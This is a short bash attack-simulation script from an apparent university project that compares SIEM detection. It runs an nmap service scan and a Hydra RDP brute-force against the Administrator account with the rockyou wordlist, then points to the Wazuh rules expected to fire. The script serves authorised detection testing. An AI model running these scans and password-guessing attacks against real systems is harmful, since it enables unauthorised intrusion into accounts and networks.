#!/usr/bin/env bash
# =============================================================================
# T1046 + T1110 Attack Simulation Script
# Project: Comparative SIEM Detection Performance — MITRE ATT&CK Assessment
# Author:  Filibbus Daniel Kajang (University of Hertfordshire, 2026)
# Usage:   sudo bash kali_attack_simulation.sh
#
# WARNING: Run ONLY against systems you own or have explicit authorisation to
# test. Use of this script against third-party systems may violate the Computer
# Misuse Act 1990 and equivalent legislation.
# =============================================================================

TARGET_IP="10.3.13.58"           # RAKU Windows 11 agent — change to your target
WORDLIST="/usr/share/wordlists/rockyou.txt"
RESULTS_FILE="attack_results_$(date +%Y%m%d_%H%M%S).txt"

echo "=============================================="
echo " Wazuh SIEM Evaluation — Attack Simulation"
echo " Target: $TARGET_IP"
echo " $(date '+%Y-%m-%d %H:%M:%S')"
echo "=============================================="

# ── T1046: Network Service Discovery (Nmap) ───────────────────────────────────
echo ""
echo "[*] T1046 — Network Service Discovery"
echo "[+] T0 (Nmap start): $(date '+%Y-%m-%d %H:%M:%S')"
sudo nmap -sS -sV -p 22,80,135,139,443,445,3389 \
  -oN "$RESULTS_FILE" "$TARGET_IP"
echo "[+] T1046 complete. Check Wazuh for Rule 533 (Level 3)."

sleep 5

# ── T1110: Brute Force — RDP (Hydra) ─────────────────────────────────────────
echo ""
echo "[*] T1110 — Brute Force: Remote Desktop Protocol"
echo "[+] T0 (Hydra start): $(date '+%Y-%m-%d %H:%M:%S')"
hydra -l Administrator -P "$WORDLIST" -t 4 -V \
  rdp://"$TARGET_IP" 2>&1 | tee -a "$RESULTS_FILE"
echo "[+] T1110 complete. Check Wazuh for Rule 60115 (Level 9)."

echo ""
echo "[+] Done — results written to $RESULTS_FILE"
